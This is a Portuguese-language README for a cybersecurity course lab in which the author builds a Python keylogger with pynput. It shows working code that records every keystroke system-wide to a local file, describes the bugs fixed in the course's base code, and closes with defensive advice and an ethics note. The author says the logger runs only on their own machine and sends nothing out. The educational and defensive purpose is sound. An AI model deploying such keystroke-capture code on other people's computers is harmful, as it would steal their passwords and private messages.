# Desafio 2 — Malware de Captura de Dados Simples (Keylogger)

Projeto feito como parte do curso de Cibersegurança da [DIO](https://dio.me), dentro da trilha prática de laboratório (máquina própria, ambiente controlado).

## 🎯 Objetivo do desafio

Construir um **keylogger** simples: um programa que, enquanto estiver rodando, captura as teclas digitadas pelo usuário e grava tudo em um arquivo de texto, de forma sequencial.

Nas minhas próprias palavras (anotação do projeto):

> 1. Vai ficar em execução seguindo o plano.
> 2. Toda vez que o usuário digitar uma tecla, o programa vai capturar essa tecla.
> 3. O que for digitado será gravado em um arquivo `.txt`.
> 4. O arquivo vai mostrar tudo o que foi digitado de forma sequencial.

## 🧠 O que é um Keylogger

**Keylogger** ("key" = tecla, "logger" = registrador) é um tipo de **malware** (*malicious software*) que registra tudo o que é digitado no teclado — letras, senhas, mensagens — sem que a vítima perceba. É uma das formas mais simples e mais perigosas de roubo de dados, porque **não importa em qual janela você está digitando** (chat, banco, e-mail): se o keylogger está rodando, ele captura tudo.

Este projeto implementa a versão **educacional**: ele roda só na minha própria máquina, em laboratório, com aviso explícito no terminal de que está ativo — o oposto de um keylogger real, que se esconde.

## 🛠️ O que foi construído

| Arquivo | Descrição | Como para |
|---|---|---|
| `keylogger_curso.py` | Versão completa, trata teclas especiais (Enter, Tab, espaço, Backspace) | `Ctrl+C` no terminal |
| `keylogger_educacional.py` | Versão simples, grava a tecla ou o nome dela entre colchetes | `Esc` |

### Como funciona (`keylogger_curso.py`)

```python
from pynput import keyboard

def on_press(key):
    with open("log.txt", "a", encoding="utf-8") as f:
        try:
            f.write(key.char)              # tecla normal (letra, número, símbolo)
        except AttributeError:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write("[BACKSPACE]")
            elif key == keyboard.Key.esc:
                f.write("[ESC]")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}]")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

- `pynput.keyboard.Listener` "escuta" o teclado do sistema em segundo plano.
- A cada tecla pressionada, `on_press` é chamado.
- Tecla normal → tem `.char`, grava direto.
- Tecla especial → não tem `.char` (cai no `except AttributeError`), e cada caso é tratado: espaço vira `" "`, Enter vira quebra de linha, Backspace vira `[BACKSPACE]`, etc.
- Teclas modificadoras (`Shift`, `Ctrl`, `Alt`, `Caps Lock`) ficam na lista `IGNORAR`, pra não poluir o log.
- Tudo é gravado em `log.txt`, em modo `"a"` (append — adiciona sem apagar o que já tem).

### Bugs corrigidos em relação ao código original do curso

O código-base enviado pelo curso tinha 3 erros que precisei entender e corrigir:

1. **Vírgula faltando** depois de `keyboard.Key.ctrl_l` dentro do conjunto `IGNORAR` — erro de sintaxe.
2. **Lógica do `except` repetida**: o código original tentava `key.char` de novo dentro do próprio `except AttributeError`, que é justamente o bloco que roda quando `key.char` **não existe**.
3. **Indentação quebrada**: os `elif` e `f.write` das teclas especiais estavam em colunas erradas, o que o Python não aceita.

## ▶️ Como testar

```powershell
cd Desktop\Malware
python keylogger_curso.py
```

1. O terminal mostra `Keylogger (versao curso) rodando. Para PARAR: aperte Ctrl+C no terminal.`
2. Digite qualquer texto, em qualquer janela do sistema (não precisa ser no terminal).
3. Aperte `Ctrl+C` para encerrar.
4. Abra `log.txt` — vai estar lá, tecla por tecla, inclusive Enter e Backspace tratados corretamente.

## ✅ Resultado do teste

**Erro encontrado (pasta errada no terminal):**

![Erro: pasta errada](images/erro-pasta-errada.png)

> Lição: o terminal roda a partir da pasta em que está. `python keylogger_curso.py` só funciona rodando de dentro de `Desktop\Malware` (`cd Desktop\Malware` antes).

**Depois de corrigir, rodando com sucesso:**

![Keylogger rodando](images/keylogger-rodando.png)

O teste funcionou como esperado. Exemplo (ilustrativo, não é o log real — por privacidade, o `log.txt` real não foi incluído neste repositório):

```
ola mundo[BACKSPACE][BACKSPACE][BACKSPACE][BACKSPACE[BACKSPACE]teste do keylogger
```

Ponto que mais chamou atenção no teste real: o keylogger capturou texto digitado **em outras janelas** (não só no editor onde eu esperava) — prova prática de que um keylogger real rouba dados "por fora", sem o programa de destino perceber nada.

## 🛡️ Lição de segurança (defesa)

Construir o ataque na prática deixa a defesa mais clara:

- **Antivírus/EDR atualizado**: detecta processos de captura de teclado suspeitos.
- **Cuidado com o que se instala**: keyloggers reais chegam por engenharia social — anexos, instaladores piratas, scripts "inofensivos".
- **Autenticação em duas etapas (2FA)**: mesmo que a senha seja capturada, um segundo fator dificulta o acesso.
- **Teclado virtual / gerenciador de senhas com autofill** em situações de risco: evita digitar a senha tecla por tecla.
- **Princípio do menor privilégio**: um usuário sem permissão de administrador reduz o que um malware consegue instalar/rodar.

## ⚠️ Nota ética e de escopo

Este keylogger foi construído e testado **exclusivamente na minha própria máquina**, para fins educacionais do curso de Cibersegurança da DIO. Ele **se anuncia** no terminal enquanto roda (diferente de um keylogger malicioso real, que se esconde) e não envia nenhum dado para fora da máquina.

Durante o laboratório, o material do curso também trazia um exemplo de **ransomware** (criptografia de arquivos + mensagem de resgate). Esse código foi **estudado apenas no nível conceitual** (como a criptografia simétrica com Fernet funciona, por que é perigoso, como se defender) e **não foi finalizado, corrigido nem publicado** — por ser uma categoria de malware destrutiva, publicar um ransomware funcional significa distribuir uma ferramenta de dano real. Este repositório contém **só o keylogger**.

## 📚 Tecnologias usadas

- Python 3.13
- [`pynput`](https://pypi.org/project/pynput/) — captura de eventos de teclado
